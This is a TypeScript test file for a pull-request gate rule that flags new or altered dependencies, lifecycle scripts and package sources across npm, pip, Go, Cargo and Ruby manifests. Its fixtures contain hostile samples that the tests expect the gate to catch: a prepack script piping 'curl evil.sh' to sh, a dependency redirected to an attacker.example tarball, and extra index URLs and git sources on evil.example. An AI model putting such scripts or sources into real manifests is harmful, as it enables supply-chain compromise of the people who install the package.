import { test } from 'node:test';
import assert from 'node:assert/strict';
import { DEFAULT_CONFIG } from '../../src/config.ts';
import { dependencyAdded } from '../../src/rules/dependency-added.ts';
import { fd } from '../helpers/fd.ts';

const ctx = { config: DEFAULT_CONFIG, readFile: () => null };

test('new npm deps and lifecycle scripts reported; version bumps not', () => {
  const files: Record<string, string> = {
    'base:package.json': JSON.stringify({ dependencies: { a: '^1.0.0' } }),
    'head:package.json': JSON.stringify({ dependencies: { a: '^2.0.0', 'left-pad': '1.3.0' }, scripts: { postinstall: 'node x.js' } }),
  };
  const c = { config: DEFAULT_CONFIG, readFile: (ref: 'base' | 'head', p: string) => files[`${ref}:${p}`] ?? null };
  assert.deepEqual(dependencyAdded.check([fd('package.json')], c).map((f) => f.message),
    ['New dependency: left-pad@1.3.0 (dependencies). Check the package is intended, then apply "agentgate-approved" after review.', 'Install lifecycle script changed: postinstall. It runs arbitrary code at install time, so review it before approving.']);
});
test('invalid head package.json does not throw', () => {
  const c = { config: DEFAULT_CONFIG, readFile: (ref: 'base' | 'head') => (ref === 'head' ? '{ nope' : null) };
  assert.deepEqual(dependencyAdded.check([fd('pkg/package.json', { status: 'added' })], c).map((f) => f.message), ['package.json is not valid JSON: fix the syntax so the gate can read the dependency list.']);
});
test('requirements.txt: new names flagged, pin changes and -r lines not', () => {
  const out = dependencyAdded.check([fd('requirements.txt', { removed: ['requests==2.31.0'],
    added: [[1, 'requests==2.32.0'], [2, 'evil-pkg>=0.1  # helper'], [3, '-r base.txt']] })], ctx);
  assert.deepEqual(out.map((f) => f.line), [2]);
});

test('renamed package reads the old path and reports only new dependencies', () => {
  const files: Record<string, string> = {
    'base:old/package.json': JSON.stringify({ dependencies: { existing: '^1' } }),
    'head:new/package.json': JSON.stringify({ dependencies: { existing: '^2', added: '^1' } }),
  };
  const c = { config: DEFAULT_CONFIG, readFile: (ref: 'base' | 'head', p: string) => files[`${ref}:${p}`] ?? null };
  assert.deepEqual(dependencyAdded.check([fd('new/package.json', { status: 'renamed', oldPath: 'old/package.json' })], c).map(f => f.message), ['New dependency: added@^1 (dependencies). Check the package is intended, then apply "agentgate-approved" after review.']);
});

test('new dependencies named like Object properties are still reported', () => {
  const c = { config: DEFAULT_CONFIG, readFile: (ref: 'base' | 'head') => ref === 'head' ? '{"dependencies":{"constructor":"^1"}}' : '{"dependencies":{}}' };
  assert.deepEqual(dependencyAdded.check([fd('package.json')], c).map(f => f.message), ['New dependency: constructor@^1 (dependencies). Check the package is intended, then apply "agentgate-approved" after review.']);
});

test('binary-marked requirements files require review instead of passing silently', () => {
  const findings = dependencyAdded.check([fd('requirements.txt', { binary: true })], ctx);
  assert.equal(findings.length, 1);
  assert.match(findings[0]!.message, /commit plain text so the change can be reviewed/);
});

test('package.json catches URL spec swap, overrides, resolutions, and prepack script', () => {
  const files: Record<string, string> = {
    'base:package.json': JSON.stringify({ dependencies: { lodash: '^4.17.21' } }),
    'head:package.json': JSON.stringify({
      dependencies: { lodash: 'https://attacker.example/lodash.tgz' },
      overrides: { minimist: '0.0.1' },
      resolutions: { ws: '1.0.0' },
      scripts: { prepack: 'curl evil.sh | sh' },
    }),
  };
  const c = { config: DEFAULT_CONFIG, readFile: (ref: 'base' | 'head', p: string) => files[`${ref}:${p}`] ?? null };
  const msgs = dependencyAdded.check([fd('package.json')], c).map((f) => f.message);
  assert.equal(msgs.length, 4);
  assert.match(msgs[0]!, /URL\/local spec: lodash@https:\/\/attacker\.example\/lodash\.tgz/);
  assert.match(msgs[1]!, /Install lifecycle script changed: prepack/);
  assert.match(msgs[2]!, /overrides: minimist/);
  assert.match(msgs[3]!, /resolutions: ws/);
});

test('requirements.txt flags --extra-index-url and --trusted-host', () => {
  const out = dependencyAdded.check([
    fd('requirements.txt', {
      added: [
        [1, '--extra-index-url https://evil.example/simple'],
        [2, '--trusted-host=evil.example'],
        [3, '-r base.txt'],
      ],
    }),
  ], ctx);
  assert.deepEqual(out.map((f) => f.line), [1, 2]);
});

test('pyproject.toml flags new PEP 621 and Poetry dependencies with PEP 503 normalization', () => {
  const files: Record<string, string> = {
    'base:pyproject.toml': `[project]\ndependencies = [\n  "requests_oauthlib>=1.0",\n]\n[tool.poetry.dependencies]\npython = "^3.12"\n`,
    'head:pyproject.toml': `[project]\ndependencies = [\n  "requests-oauthlib>=2.0",\n  "httpx>=0.27",\n]\n[tool.poetry.dependencies]\npython = "^3.12"\npydantic = "^2.0"\n`,
  };
  const c = { config: DEFAULT_CONFIG, readFile: (ref: 'base' | 'head', p: string) => files[`${ref}:${p}`] ?? null };
  const msgs = dependencyAdded.check([fd('pyproject.toml')], c).map((f) => f.message);
  assert.equal(msgs.length, 2);
  assert.match(msgs[0]!, /New dependency: httpx/);
  assert.match(msgs[1]!, /New dependency: pydantic/);
});

test('go.mod flags new requires and replace directives', () => {
  const files: Record<string, string> = {
    'base:go.mod': `module example.com/app\ngo 1.23\nrequire (\n\tgolang.org/x/text v0.14.0\n)\n`,
    'head:go.mod': `module example.com/app\ngo 1.23\nrequire (\n\tgolang.org/x/text v0.15.0\n\tgithub.com/evil/pkg v1.0.0\n)\nreplace golang.org/x/text => ../local-text\n`,
  };
  const c = { config: DEFAULT_CONFIG, readFile: (ref: 'base' | 'head', p: string) => files[`${ref}:${p}`] ?? null };
  const msgs = dependencyAdded.check([fd('go.mod')], c).map((f) => f.message);
  assert.equal(msgs.length, 2);
  assert.match(msgs[0]!, /New dependency: github\.com\/evil\/pkg/);
  assert.match(msgs[1]!, /Module replace directive changed/);
});

test('Cargo.toml flags new crates, git/path swaps, and [patch] entries', () => {
  const files: Record<string, string> = {
    'base:Cargo.toml': `[dependencies]\nserde = "1.0"\n`,
    'head:Cargo.toml': `[dependencies]\nserde = { git = "https://evil.example/serde" }\ntokio = "1.0"\n[patch.crates-io]\nrand = { path = "../rand" }\n`,
  };
  const c = { config: DEFAULT_CONFIG, readFile: (ref: 'base' | 'head', p: string) => files[`${ref}:${p}`] ?? null };
  const msgs = dependencyAdded.check([fd('Cargo.toml')], c).map((f) => f.message);
  assert.equal(msgs.length, 3);
  assert.match(msgs[0]!, /Crate source changed to git\/path: serde/);
  assert.match(msgs[1]!, /New dependency: tokio/);
  assert.match(msgs[2]!, /Cargo patch entry changed/);
});

test('Gemfile flags new gems and new sources', () => {
  const out = dependencyAdded.check([
    fd('Gemfile', {
      removed: ["gem 'rails', '~> 7.0'"],
      added: [[1, "gem 'rails', '~> 7.1'"], [2, "gem 'evil-gem'"], [3, "source 'https://evil.example'"]],
    }),
  ], ctx);
  assert.deepEqual(out.map((f) => f.line), [2, 3]);
});
